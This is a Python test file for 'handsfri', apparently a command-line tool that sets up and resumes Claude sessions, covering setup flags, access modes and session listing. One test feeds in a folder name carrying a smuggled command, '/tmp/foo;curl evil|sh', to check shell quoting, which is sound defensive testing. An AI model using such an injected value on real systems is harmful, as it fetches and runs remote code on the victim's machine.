import argparse
import json
import platform
import shlex

import pytest

from handsfri import cli, onboarding
from handsfri.config import AccessMode, load_config


def test_resume_command_quotes_hostile_folder_names():
    if platform.system() == "Windows":
        pytest.skip("POSIX shell quoting")
    command = cli.resume_command("/tmp/foo;curl evil|sh", "abc-123")
    assert shlex.split(command) == ["cd", "/tmp/foo;curl evil|sh", "&&", "claude", "--resume", "abc-123"]


def test_setup_with_flags_writes_settings_and_mode_changes_them(tmp_path, monkeypatch, capsys):
    monkeypatch.setenv("HANDSFRI_HOME", str(tmp_path / "home"))
    monkeypatch.setattr(onboarding, "ensure_claude_login", lambda: None)
    monkeypatch.setattr(onboarding, "finish", lambda url, interactive: print(url))
    args = ["setup", "--mode", "full", "--tunnel", "none", "--public-url", "https://box.example/mcp", "--no-service"]
    cli.main([*args, "--home", str(tmp_path), "--projects", str(tmp_path), "--model", "", "--yes"])
    config = load_config(tmp_path / "home" / "config.json")
    assert config.access_mode is AccessMode.FULL and config.model is None and config.project_roots == (tmp_path,)
    cli.main(["mode", "read-only"])
    assert load_config(tmp_path / "home" / "config.json").access_mode is AccessMode.READ_ONLY
    assert "https://box.example/mcp" in capsys.readouterr().out


def test_setup_asks_no_folder_questions_and_uses_home(tmp_path, monkeypatch):
    monkeypatch.setattr(onboarding.Path, "home", lambda: tmp_path)
    monkeypatch.setattr(onboarding, "ensure_claude_login", lambda: None)
    monkeypatch.setattr(onboarding, "finish", lambda url, interactive: None)
    asked = []
    prompter = onboarding.Prompter(False, read=lambda prompt: asked.append(prompt) or "")
    args = argparse.Namespace(
        mode="full",
        home=None,
        projects=None,
        tunnel="none",
        public_url="https://box.example/mcp",
        port=8765,
        model="",
        no_service=True,
        yes=False,
    )
    onboarding.run_setup(args, tmp_path / "settings", prompter)
    config = load_config(tmp_path / "settings" / "config.json")
    assert config.home_dir == tmp_path and config.project_roots == (tmp_path,)
    assert not [p for p in asked if "older" in p.lower()]


def test_setup_starts_at_login_without_asking(tmp_path, monkeypatch):
    monkeypatch.setattr(onboarding.Path, "home", lambda: tmp_path)
    monkeypatch.setattr(onboarding, "ensure_claude_login", lambda: None)
    monkeypatch.setattr(onboarding, "finish", lambda url, interactive: None)
    installed = []
    monkeypatch.setattr(onboarding.service, "install", lambda folder: installed.append(folder) or "log")
    asked = []
    prompter = onboarding.Prompter(False, read=lambda prompt: asked.append(prompt) or "")
    args = argparse.Namespace(
        mode="full",
        home=None,
        projects=None,
        tunnel="none",
        public_url="https://box.example/mcp",
        port=8765,
        model="",
        no_service=False,
        yes=False,
    )
    onboarding.run_setup(args, tmp_path / "settings", prompter)
    assert installed == [tmp_path / "settings"] and asked == []


def test_sessions_lists_resume_commands(tmp_path, monkeypatch, capsys):
    monkeypatch.setenv("HANDSFRI_HOME", str(tmp_path))
    rows = [
        {"id": 1, "place": "finance", "cwd": "/p/finance", "state": "done", "request": "status?", "session_id": "s1"},
        {"id": 2, "place": "home", "cwd": "/h", "state": "working", "request": "x", "session_id": None},
    ]
    (tmp_path / "tasks.json").write_text(json.dumps(rows))
    cli.main(["sessions"])
    out = capsys.readouterr().out
    assert "Task 1 (finance, done): status?" in out and "claude --resume" in out and "s1" in out
    assert out.count("--resume") == 1


def test_bad_settings_stop_with_a_clear_error(tmp_path, monkeypatch):
    monkeypatch.setenv("HANDSFRI_HOME", str(tmp_path))
    with pytest.raises(SystemExit, match="handsfri setup"):
        cli.main(["mode"])
